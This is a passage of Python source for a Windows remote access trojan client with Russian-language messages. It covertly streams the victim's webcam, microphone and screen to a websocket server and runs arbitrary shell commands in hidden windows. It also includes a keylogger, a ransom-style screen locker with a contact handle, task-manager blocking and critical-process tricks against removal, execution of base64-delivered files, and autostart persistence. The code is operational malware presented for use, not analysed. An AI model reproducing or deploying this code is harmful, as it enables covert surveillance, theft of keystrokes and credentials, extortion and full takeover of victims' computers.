            ok, buf = cv2.imencode(".jpg", frame, [int(cv2.IMWRITE_JPEG_QUALITY), 40])
            if ok:
                with ws_lock:
                    conn, loop = ws_conn, ws_loop
                if conn and loop and loop.is_running():
                    try:
                        fut = asyncio.run_coroutine_threadsafe(conn.send(b"WEBCAM:" + buf.tobytes()), loop)
                        fut.result(timeout=0.3)
                        last_send = time.time()
                    except Exception:
                        pass
    except Exception as e:
        print(f"[CAM] error: {e}", flush=True)
    finally: cap.release()

def stream_mic():
    if sd is None: 
        send_ws_json({"type": "log", "text": "[MIC] sounddevice not installed"})
        return
    _mic_stop_event.clear()
    mic_queue = queue.Queue(maxsize=8)

    b, a = None, None
    if HAVE_SCIPY:
        try:
            b, a = butter(2, 120.0 / (44100 / 2), btype='high')
        except Exception as e:
            pass

    def callback(indata, frames, time_info, status):
        if _mic_stop_event.is_set(): return
        try:
            if indata.dtype == np.int16:
                x = indata[:, 0].astype(np.float32) / 32768.0
            else:
                x = indata[:, 0].astype(np.float32)

            if b is not None:
                y = lfilter(b, a, x).astype(np.float32)
            else:
                y = x

            rms = float(np.sqrt(np.mean(y**2)))
            if rms < 0.002:
                y = np.zeros_like(y)

            pcm = np.clip(y * 32767.0, -32768, 32767).astype(np.int16).tobytes()
            if mic_queue.full():
                try: mic_queue.get_nowait()
                except: pass
            mic_queue.put_nowait(pcm)
        except: pass

    def _mic_sender():
        while not _mic_stop_event.is_set():
            try:
                chunk = mic_queue.get(timeout=0.5)
                send_ws_bin_direct(b"MIC:" + chunk)
            except queue.Empty: continue
            except: pass

    threading.Thread(target=_mic_sender, daemon=True).start()
    try:
        with sd.InputStream(channels=1, samplerate=44100, dtype="int16",
                            callback=callback, blocksize=1024, latency='low'):
            while not _mic_stop_event.is_set(): time.sleep(0.1)
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[MIC] Ошибка: {e}"})

# --- ПРИЕМ ГОЛОСА С ПК (СЕРВЕРА) ---
_voice_player = None

def start_voice_player():
    global _voice_player
    if sd is None: return
    if _voice_player is not None: return
    
    try:
        _voice_player = sd.OutputStream(samplerate=44100, channels=1, dtype='int16', blocksize=1024)
        _voice_player.start()
        send_ws_json({"type": "log", "text": "[VOICE] Плеер готов."})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[VOICE] Ошибка плеера: {e}"})

def stop_voice_player():
    global _voice_player
    if _voice_player:
        try:
            _voice_player.stop()
            _voice_player.close()
        except: pass
        _voice_player = None

def handle_voice_data(pcm_bytes):
    global _voice_player
    if _voice_player is None:
        start_voice_player()
    if _voice_player:
        try:
            _voice_player.write(pcm_bytes)
        except: pass
# ------------------------------------

def _run_cmd_shell(cmd):
    try:
        flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)
        full = f'chcp 65001>nul & {cmd}'
        r = subprocess.check_output(full, shell=True, stderr=subprocess.STDOUT, timeout=15, creationflags=flags)
        send_ws_json({"type": "log", "text": r.decode("utf-8", errors="replace")})
    except Exception as e: 
        send_ws_json({"type": "log", "text": f"Ошибка команды: {e}"})

def handle_command(cmd):
    parts = cmd.split(" ", 1)
    name = parts[0].lower()
    args = parts[1] if len(parts) > 1 else ""

    if name == "stream":
        p = args.split()
        fps = int(p[0]) if len(p) > 0 and p[0].isdigit() else 35
        qual = int(p[1]) if len(p) > 1 and p[1].isdigit() else 65
        maxw = int(p[2]) if len(p) > 2 and p[2].isdigit() else 1280
        _stream_stop_event.set()
        time.sleep(0.2)
        threading.Thread(target=stream_screen, args=(fps, qual, maxw), daemon=True).start()
    elif name == "stop_stream": _stream_stop_event.set()
    
    elif name == "start_mic":
        _mic_stop_event.set()
        time.sleep(0.2)
        threading.Thread(target=stream_mic, daemon=True).start()
    elif name == "stop_mic": _mic_stop_event.set()
    
    elif name == "start_voice": start_voice_player()
    elif name == "stop_voice": stop_voice_player()

    elif name == "webcam_on":
        _cam_stop_event.set()
        time.sleep(0.2)
        threading.Thread(target=stream_webcam, daemon=True).start()
    elif name == "webcam_off": _cam_stop_event.set()

    elif name == "effect_shake": effect_shake(int(args) if args.isdigit() else 5)
    elif name == "effect_invert": effect_invert(int(args) if args.isdigit() else 5)
    elif name == "effect_monitor": effect_monitor_off(int(args) if args.isdigit() else 5)
    elif name == "bsod": effect_bsod(int(args) if args.isdigit() else 5)
    elif name == "prank_screamer": run_screamer()
    elif name == "open_url":
        url = args.strip()
        if not url.startswith(("http://", "https://")): url = "https://" + url
        webbrowser.open(url)
    elif name == "lock_pc":
        seg = args.split("|||", 2)
        pwd = seg[0].strip() if len(seg) > 0 else "123"
        txt = seg[1] if len(seg) > 1 else "Заблокировано"
        tg = seg[2] if len(seg) > 2 else "@contact"
        threading.Thread(target=run_locker, args=(pwd, txt, tg), daemon=True).start()
    elif name == "unlock_pc": unlock_locker()

    elif name == "make_critical": make_critical()
    elif name == "toggle_taskmgr": toggle_taskmgr()
    elif name == "kill_rat": kill_rat()
    elif name == "kill_client": os._exit(0)
    
    elif name == "sound_on": set_system_mute(False)
    elif name == "sound_off": set_system_mute(True)

    elif name == "kl_start": start_keylogger()
    elif name == "kl_stop": stop_keylogger()
    elif name == "kl_clear":
        _kl_buffer.clear()
        send_ws_json({"type": "log", "text": "[KL] буфер очищен."})

    elif name.startswith("sys_"): sys_info(name)
    elif name == "kill_proc": kill_proc(args)

    elif name == "run_file_b64":
        if "|||" in args:
            filename, b64 = args.split("|||", 1)
            threading.Thread(target=run_file_b64, args=(filename, b64), daemon=True).start()
    else:
        threading.Thread(target=_run_cmd_shell, args=(cmd,), daemon=True).start()

# --- УПРАВЛЕНИЕ МЫШЬЮ И КЛАВИАТУРОЙ ---
def handle_mouse_command(cmd_data):
    action = cmd_data.get("action")
    x = cmd_data.get("x")
    y = cmd_data.get("y")
    button = cmd_data.get("button")
    
    if action == "move":
        ctypes.windll.user32.SetCursorPos(int(x), int(y))
    elif action == "click":
        ctypes.windll.user32.SetCursorPos(int(x), int(y))
        if button == "left":
            ctypes.windll.user32.mouse_event(0x0002, 0, 0, 0, 0)
            ctypes.windll.user32.mouse_event(0x0004, 0, 0, 0, 0)
        elif button == "right":
            ctypes.windll.user32.mouse_event(0x0008, 0, 0, 0, 0)
            ctypes.windll.user32.mouse_event(0x0010, 0, 0, 0, 0)
    elif action == "scroll":
        ctypes.windll.user32.mouse_event(0x0800, 0, 0, int(button), 0)

def handle_keyboard_command(cmd_data):
    key = cmd_data.get("key")
    if not keyboard or not key: return
    try:
        keyboard.press_and_release(key)
    except: pass
# --------------------------------------

async def connect():
    global ws_conn, ws_loop
    ws_loop = asyncio.get_running_loop()
    url = f"{SERVER_WS}/{CLIENT_ID}?token={CLIENT_TOKEN}"
    ssl_ctx = ssl._create_unverified_context() if url.startswith("wss") else None
    
    while True:
        try:
            print(f"[WS] Connecting to {url}...", flush=True)
            async with websockets.connect(url, max_size=200 * 1024 * 1024, ssl=ssl_ctx, ping_interval=20, ping_timeout=20, close_timeout=5, compression=None) as ws:
                try:
                    sock = ws.transport.get_extra_info('socket')
                    if sock: sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                except: pass
                ws_conn = ws
                print("[WS] Connected successfully!", flush=True)
                send_ws_json({"type": "log", "text": f"[AGENT] подключён как {CLIENT_ID}"})
                
                async def ping_task():
                    while True:
                        try:
                            await asyncio.sleep(15)
                            await ws.send(json.dumps({"type": "ping"}))
                        except Exception:
                            break
                ping_task_obj = asyncio.create_task(ping_task())
                
                async for msg in ws:
                    if isinstance(msg, bytes):
                        if msg.startswith(b"VOICE:"):
                            handle_voice_data(msg[6:])
                    elif isinstance(msg, str):
                        try:
                            d = json.loads(msg)
                            if "cmd" in d: threading.Thread(target=handle_command, args=(d["cmd"],), daemon=True).start()
                            elif "mouse" in d: handle_mouse_command(d["mouse"])
                            elif "keyboard" in d: handle_keyboard_command(d["keyboard"])
                        except: pass
                
                ping_task_obj.cancel()
        except Exception as e:
            print(f"[WS] Connection error: {e}", flush=True)
        finally: ws_conn = None
        await asyncio.sleep(3)

if __name__ == "__main__":
    install_autostart()
    threading.Thread(target=lambda: asyncio.run(connect()), daemon=True).start()
    while True: time.sleep(3600)
